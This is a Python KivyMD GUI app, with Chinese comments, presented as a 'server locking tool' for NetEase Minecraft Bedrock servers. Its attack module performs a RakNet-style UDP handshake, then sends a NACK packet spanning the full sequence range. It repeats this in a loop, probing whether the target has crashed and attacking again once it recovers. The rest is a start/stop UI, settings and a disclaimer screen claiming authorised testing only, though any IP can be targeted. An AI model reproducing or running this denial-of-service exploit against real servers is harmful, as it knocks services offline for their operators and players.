#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
网易我的世界服务器锁定工具 - GUI 版 (KivyMD)
仅供合法授权测试使用，请遵守免责协议。
"""

import socket
import struct
import random
import time
import threading
import json
import os
from typing import Optional, Tuple

from kivy import Config
Config.set('graphics', 'resizable', False)          # 固定窗口尺寸
Config.set('graphics', 'width', '360')
Config.set('graphics', 'height', '640')

from kivy.app import App
from kivy.uix.screenmanager import ScreenManager, Screen
from kivy.uix.image import Image
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.popup import Popup
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.uix.textinput import TextInput
from kivy.uix.scrollview import ScrollView
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.graphics import Color, Rectangle
from kivy.properties import StringProperty, ObjectProperty
from kivy.utils import get_color_from_hex

from kivymd.app import MDApp
from kivymd.uix.dialog import MDDialog
from kivymd.uix.button import MDRaisedButton, MDFlatButton
from kivymd.uix.textfield import MDTextField
from kivymd.uix.card import MDCard
from kivymd.uix.toolbar import MDToolbar
from kivymd.uix.label import MDLabel
from kivymd.uix.switch import MDSwitch
from kivymd.uix.selectioncontrol import MDCheckbox
from kivymd.uix.filemanager import MDFileManager
from kivymd.toast import toast

# ==================== 核心攻击模块（原样移植） ====================
MAGIC = b'\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78'

def handshake(host: str, port: int) -> Optional[socket.socket]:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(3.0)
    guid = random.getrandbits(64)

    pkt = bytes([0x05]) + MAGIC + bytes([8]) + b'\x00' * (1400 - 18)
    sock.sendto(pkt, (host, port))
    try:
        r, _ = sock.recvfrom(2048)
        if not r or r[0] != 0x06:
            sock.close()
            return None
    except socket.timeout:
        sock.close()
        return None

    ip_enc = bytes(b ^ 0xFF for b in socket.inet_aton(host))
    pkt = (bytes([0x07]) + MAGIC
           + bytes([0x04]) + ip_enc + struct.pack('>H', port)
           + struct.pack('>H', 1400)
           + struct.pack('>Q', guid))
    sock.sendto(pkt, (host, port))
    try:
        r, _ = sock.recvfrom(2048)
        if not r or r[0] != 0x08:
            sock.close()
            return None
    except socket.timeout:
        sock.close()
        return None

    conn_req = bytes([0x09]) + struct.pack('>Q', guid) + struct.pack('>Q', 0) + bytes([0])
    frame = bytes([0x40]) + struct.pack('>H', len(conn_req) * 8) + struct.pack('<I', 0)[:3] + conn_req
    sock.sendto(bytes([0x84]) + struct.pack('<I', 0)[:3] + frame, (host, port))

    for _ in range(12):
        try:
            r, addr = sock.recvfrom(2048)
            if r[0] == 0x84:
                seq = struct.unpack('<I', r[1:4] + b'\x00')[0]
                sock.sendto(bytes([0xC0, 0x00, 0x01,
                                   seq & 0xFF, (seq >> 8) & 0xFF, (seq >> 16) & 0xFF, 0x00]),
                            (host, port))
                if r[4] == 0x60 and len(r) > 14 and r[14] == 0x10:
                    entry4 = bytes([0x04]) + socket.inet_aton(host) + struct.pack('>H', port) + b'\x00' * 10
                    entry6 = bytes([0x06]) + b'\x00' * 28
                    nic = bytes([0x13]) + entry4 + entry6 * 9 + struct.pack('>Q', 0) + struct.pack('>Q', 0)
                    f2 = bytes([0x40]) + struct.pack('>H', len(nic) * 8) + struct.pack('<I', 1)[:3] + nic
                    sock.sendto(bytes([0x84]) + struct.pack('<I', 1)[:3] + f2, (host, port))
                    return sock
        except Exception:
            pass

    sock.close()
    return None

def nack_all(sock: socket.socket, host: str, port: int):
    pkt = (bytes([0xA0, 0x00, 0x01])
           + bytes([0x00])
           + struct.pack('<I', 0x000000)[:3]
           + struct.pack('<I', 0xFFFFFF)[:3])
    sock.sendto(pkt, (host, port))

def probe(host: str, port: int, timeout: float = 5.0) -> bool:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(bytes([0x05]) + MAGIC + bytes([8]) + b'\x00' * 20, (host, port))
    try:
        r, _ = s.recvfrom(256)
        return r[0] in (0x06, 0x08, 0x19)
    except Exception:
        return False
    finally:
        s.close()

def wait_until_alive(host: str, port: int, total: float = 10.0, interval: float = 1.0) -> bool:
    deadline = time.time() + total
    while time.time() < deadline:
        if probe(host, port, timeout=min(interval, deadline - time.time())):
            return True
        time.sleep(0.1)
    return False

def send_reset(host: str, port: int, timeout: float = 5.0) -> bool:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        s.sendto(bytes([0x05]) + MAGIC + bytes([8]) + b'\x00' * 20, (host, port))
        r, _ = s.recvfrom(256)
        return r[0] in (0x06, 0x08, 0x19)
    except Exception:
        return False
    finally:
        s.close()

# ==================== 攻击控制器（线程安全） ====================
class AttackController:
    def __init__(self, update_callback):
        self.update_callback = update_callback  # 用于向UI发送日志
        self._running = False
        self._thread = None
        self._stop_flag = False

        # 攻击参数
        self.sleep_after_nack = 5.0
        self.probe_timeout = 5.0
        self.recovery_wait = 10.0

    def start(self, host: str, port: int):
        if self._running:
            return
        self._stop_flag = False
        self._running = True
        self._thread = threading.Thread(target=self._attack_loop, args=(host, port))
        self._thread.daemon = True
        self._thread.start()

    def stop(self):
        self._stop_flag = True
        self._running = False

    def _log(self, msg):
        if self.update_callback:
            Clock.schedule_once(lambda dt: self.update_callback(msg))

    def _attack_loop(self, host, port):
        self._log(f"[启动攻击] 目标 {host}:{port}")
        if not probe(host, port, timeout=self.probe_timeout):
            self._log("[错误] 目标不可达，请检查IP和端口")
            self._running = False
            return

        loop_num = 0
        crash_count = 0
        dead_streak = 0
        while not self._stop_flag:
            loop_num += 1
            self._log(f"[循环 {loop_num}] (崩溃次数: {crash_count})")

            sock = handshake(host, port)
            if sock is None:
                self._log("[错误] 握手失败")
                time.sleep(0.5)
                continue

            self._log("[信息] 握手成功，发送NACK...")
            nack_all(sock, host, port)
            time.sleep(self.sleep_after_nack)
            sock.close()

            if not probe(host, port, timeout=self.probe_timeout):
                crash_count += 1
                self._log(f"[警告] 目标崩溃 (总计: {crash_count})")
                self._log(f"[信息] 等待服务恢复 (最长{self.recovery_wait}s)...")
                if wait_until_alive(host, port, total=self.recovery_wait, interval=1.0):
                    dead_streak = 0
                    self._log("[信息] 服务已恢复")
                else:
                    dead_streak += 1
                    self._log(f"[警告] {self.recovery_wait}秒无响应，等待30秒 (连续失败: {dead_streak}/2)...")
                    if dead_streak >= 2:
                        self._log("[错误] 连续2次失败，退出攻击")
                        break
                    time.sleep(30.0)
            else:
                dead_streak = 0
                time.sleep(0.2)

            if self._stop_flag:
                break

        self._running = False
        self._log("[攻击已停止]")

# ==================== UI界面（Screen） ====================
class DisclaimerScreen(Screen):
    """免责协议界面"""
    def on_enter(self):
        self.ids.disclaimer_text.text = """
本工具（网易我的世界服务器锁定工具）仅供合法用途使用。

1. 用户应自行承担使用本工具的一切风险。开发者不对因使用本工具造成的任何
   数据丢失、设备损坏、法律责任或其他损失负责。

2. 用户应遵守所在国家/地区的法律法规，不得将本工具用于非法目的。

3. 本工具仅用于对明确授权的目标进行安全测试，或对不良服务器进行合规维权。

4. 若不同意本协议，请立即退出程序。
        """

    def agree(self):
        app = MDApp.get_running_app()
        app.settings['disclaimer_accepted'] = True
        app.save_settings()
        app.root.current = 'main'

    def disagree(self):
        MDApp.get_running_app().stop()


class MainScreen(Screen):
    """主界面"""
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.attack_ctrl = None
        self.is_attacking = False

    def on_enter(self):
        app = MDApp.get_running_app()
        # 加载背景图片
        bg_path = app.settings.get('background_image', '')
        if bg_path and os.path.exists(bg_path):
            self.ids.bg_image.source = bg_path
        else:
            self.ids.bg_image.source = ''  # 清空

        # 加载参数到界面
        self.ids.sleep_input.text = str(app.settings.get('sleep_after_nack', 5.0))
        self.ids.probe_input.text = str(app.settings.get('probe_timeout', 5.0))
        self.ids.recovery_input.text = str(app.settings.get('recovery_wait', 10.0))

    def start_attack(self):
        if self.is_attacking:
            toast("攻击正在进行中")
            return
        host = self.ids.host_input.text.strip()
        port_str = self.ids.port_input.text.strip()
        if not host or not port_str:
            toast("请填写目标IP和端口")
            return
        try:
            port = int(port_str)
        except ValueError:
            toast("端口必须为数字")
            return

        # 从界面读取参数
        try:
            sleep = float(self.ids.sleep_input.text)
            probe = float(self.ids.probe_input.text)
            recovery = float(self.ids.recovery_input.text)
        except ValueError:
            toast("参数必须为数字")
            return

        # 保存参数到设置
        app = MDApp.get_running_app()
        app.settings['sleep_after_nack'] = sleep
        app.settings['probe_timeout'] = probe
        app.settings['recovery_wait'] = recovery
        app.save_settings()

        # 创建攻击控制器
        self.attack_ctrl = AttackController(self.update_log)
        self.attack_ctrl.sleep_after_nack = sleep
        self.attack_ctrl.probe_timeout = probe
        self.attack_ctrl.recovery_wait = recovery

        self.is_attacking = True
        self.ids.log_text.text = ""  # 清空日志
        self.ids.start_btn.text = "停止攻击"
        self.ids.start_btn.md_bg_color = get_color_from_hex("#e53935")  # 红色

        # 启动攻击线程
        self.attack_ctrl.start(host, port)

    def stop_attack(self):
        if self.attack_ctrl and self.is_attacking:
            self.attack_ctrl.stop()
            self.is_attacking = False
            self.ids.start_btn.text = "开始攻击"
            self.ids.start_btn.md_bg_color = get_color_from_hex("#1e88e5")  # 蓝色

    def toggle_attack(self):
        if self.is_attacking:
            self.stop_attack()
        else:
            self.start_attack()

    def update_log(self, msg):
        """向日志区域追加消息（线程安全）"""
        self.ids.log_text.text += msg + "\n"
        # 自动滚动到底部
        self.ids.log_scroll.scroll_y = 0

    def send_reset(self):
        host = self.ids.host_input.text.strip()
        port_str = self.ids.port_input.text.strip()
        if not host or not port_str:
            toast("请填写目标IP和端口")
            return
        try:
            port = int(port_str)
        except ValueError:
            toast("端口必须为数字")
            return
        app = MDApp.get_running_app()
        timeout = app.settings.get('probe_timeout', 5.0)
        self.update_log(f"[发送重置包] 目标 {host}:{port}")
        if send_reset(host, port, timeout=timeout):
            self.update_log("[成功] 目标响应正常，已解除封禁")
        else:
            self.update_log("[失败] 目标无响应，可能仍处于封禁状态")

    def open_settings(self):
        app = MDApp.get_running_app()
        app.root.current = 'settings'


class SettingsScreen(Screen):
    """设置界面"""
    def on_enter(self):
        app = MDApp.get_running_app()
        # 显示当前背景图片路径
        bg_path = app.settings.get('background_image', '')
        self.ids.bg_label.text = f"当前背景: {os.path.basename(bg_path) if bg_path else '无'}"

    def choose_background(self):
        app = MDApp.get_running_app()
        file_manager = MDFileManager(
            exit_manager=self.exit_file_manager,
            select_path=self.select_background,
            preview=True
        )
        file_manager.show(os.path.expanduser('~'))

    def exit_file_manager(self, *args):
        app = MDApp.get_running_app()
        app.file_manager = None

    def select_background(self, path):
        app = MDApp.get_running_app()
        app.settings['background_image'] = path
        app.save_settings()
        self.ids.bg_label.text = f"当前背景: {os.path.basename(path)}"
        toast("背景图片已更新")
        app.file_manager = None

    def reset_background(self):
        app = MDApp.get_running_app()
        app.settings['background_image'] = ''
        app.save_settings()
        self.ids.bg_label.text = "当前背景: 无"
        toast("背景已重置")

    def go_back(self):
        MDApp.get_running_app().root.current = 'main'


# ==================== KivyMD 应用主类 ====================
class McSLockApp(MDApp):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.settings_file = os.path.join(os.path.expanduser("~/.config/lock-tool-gui"), "settings.json")
        self.settings = self.load_settings()
        self.file_manager = None
        self.title = "McSLock"

    def build(self):
        self.theme_cls.primary_palette = "Blue"
        self.theme_cls.theme_style = "Dark"  # 或 "Light"
        self.theme_cls.accent_palette = "Red"

        # 加载 KV 字符串（内联）
        return Builder.load_string(kv_string)

    def load_settings(self) -> dict:
        default = {
            "disclaimer_accepted": False,
            "sleep_after_nack": 5.0,
            "probe_timeout": 5.0,
            "recovery_wait": 10.0,
            "background_image": ""
        }
        if os.path.exists(self.settings_file):
            try:
                with open(self.settings_file, 'r') as f:
                    data = json.load(f)
                    for k in default:
                        if k not in data:
                            data[k] = default[k]
                    return data
            except:
                pass
        return default

    def save_settings(self):
        os.makedirs(os.path.dirname(self.settings_file), mode=0o700, exist_ok=True)
        with open(self.settings_file, 'w') as f:
            json.dump(self.settings, f, indent=2)

    def on_start(self):
        # 如果未接受免责协议，跳转到免责界面
        if not self.settings.get("disclaimer_accepted", False):
            self.root.current = 'disclaimer'
        else:
            self.root.current = 'main'


# ==================== KV 布局（UI 设计） ====================
kv_string = """
ScreenManager:
    DisclaimerScreen:
        name: 'disclaimer'
    MainScreen:
        name: 'main'
    SettingsScreen:
        name: 'settings'

<DisclaimerScreen>:
    MDBoxLayout:
        orientation: 'vertical'
        md_bg_color: app.theme_cls.backgroundColor

        MDToolbar:
            title: "免责协议"
            elevation: 10

        ScrollView:
            MDLabel:
                id: disclaimer_text
                text: ""
                font_style: 'Body1'
                theme_text_color: 'Primary'
                size_hint_y: None
                height: self.texture_size[1]
                padding: dp(20), dp(10)

        MDFlatButton:
            text: "拒绝"
            on_release: root.disagree()
            pos_hint: {'center_x': 0.3}
        MDRaisedButton:
            text: "同意"
            on_release: root.agree()
            pos_hint: {'center_x': 0.7}

<MainScreen>:
    MDBoxLayout:
        orientation: 'vertical'
        md_bg_color: app.theme_cls.backgroundColor

        # 背景图片层（位于最底层）
        Image:
            id: bg_image
            source: ''
            allow_stretch: True
            keep_ratio: False
            opacity: 0.3
            size_hint: 1, 1
            pos_hint: {'x': 0, 'y': 0}

        MDToolbar:
            title: "McSLock 服务器锁定"
            right_action_items: [['cog', lambda x: root.open_settings()]]

        ScrollView:
            do_scroll_x: False
            MDBoxLayout:
                orientation: 'vertical'
                adaptive_height: True
                padding: dp(10)
                spacing: dp(8)

                MDCard:
                    orientation: 'vertical'
                    padding: dp(10)
                    size_hint_y: None
                    height: self.minimum_height

                    MDTextField:
                        id: host_input
                        hint_text: "目标 IP"
                        helper_text: "例如 192.168.1.1"
                        helper_text_mode: "on_focus"
                        size_hint_y: None
                        height: dp(50)

                    MDTextField:
                        id: port_input
                        hint_text: "端口"
                        helper_text: "默认 19132"
                        helper_text_mode: "on_focus"
                        input_filter: 'int'
                        size_hint_y: None
                        height: dp(50)

                MDCard:
                    orientation: 'vertical'
                    padding: dp(10)
                    size_hint_y: None
                    height: self.minimum_height

                    MDLabel:
                        text: "攻击参数"
                        font_style: 'Subtitle1'

                    MDBoxLayout:
                        orientation: 'horizontal'
                        size_hint_y: None
                        height: dp(50)

                        MDTextField:
                            id: sleep_input
                            hint_text: "NACK后等待(秒)"
                            input_filter: 'float'
                            text: "5.0"
                            size_hint_x: 0.33
                            helper_text: "sleep"
                            helper_text_mode: "on_focus"

                        MDTextField:
                            id: probe_input
                            hint_text: "探测超时(秒)"
                            input_filter: 'float'
                            text: "5.0"
                            size_hint_x: 0.33
                            helper_text: "probe"
                            helper_text_mode: "on_focus"

                        MDTextField:
                            id: recovery_input
                            hint_text: "恢复等待(秒)"
                            input_filter: 'float'
                            text: "10.0"
                            size_hint_x: 0.33
                            helper_text: "recovery"
                            helper_text_mode: "on_focus"

                MDCard:
                    orientation: 'vertical'
                    padding: dp(10)
                    size_hint_y: None
                    height: dp(180)

                    MDLabel:
                        text: "日志输出"
                        font_style: 'Subtitle1'

                    ScrollView:
                        id: log_scroll
                        do_scroll_x: False
                        MDTextInput:
                            id: log_text
                            text: ""
                            readonly: True
                            multiline: True
                            size_hint_y: None
                            height: dp(120)
                            background_color: app.theme_cls.backgroundColor

                MDBoxLayout:
                    orientation: 'horizontal'
                    size_hint_y: None
                    height: dp(60)
                    spacing: dp(5)

                    MDRaisedButton:
                        id: start_btn
                        text: "开始攻击"
                        md_bg_color: 0.12, 0.53, 0.90, 1  # 蓝色
                        on_release: root.toggle_attack()
                        size_hint_x: 0.5

                    MDRaisedButton:
                        text: "发送重置"
                        md_bg_color: 0.9, 0.6, 0.1, 1  # 橙色
                        on_release: root.send_reset()
                        size_hint_x: 0.5

<SettingsScreen>:
    MDBoxLayout:
        orientation: 'vertical'
        md_bg_color: app.theme_cls.backgroundColor

        MDToolbar:
            title: "设置"
            left_action_items: [['arrow-left', lambda x: root.go_back()]]

        ScrollView:
            MDBoxLayout:
                orientation: 'vertical'
                padding: dp(10)
                spacing: dp(20)
                adaptive_height: True

                MDLabel:
                    text: "背景图片"
                    font_style: 'Subtitle1'

                MDLabel:
                    id: bg_label
                    text: "当前背景: 无"
                    theme_text_color: 'Secondary'

                MDRaisedButton:
                    text: "选择图片"
                    on_release: root.choose_background()

                MDFlatButton:
                    text: "重置为默认"
                    on_release: root.reset_background()

                MDLabel:
                    text: "关于"
                    font_style: 'Subtitle1'
                MDLabel:
                    text: "McSLock v3.0 GUI\n开发者：Z组织科技团队\n仅供合法测试使用"
                    theme_text_color: 'Secondary'
"""

# ==================== 启动程序 ====================
if __name__ == '__main__':
    from kivy.lang import Builder
    McSLockApp().run()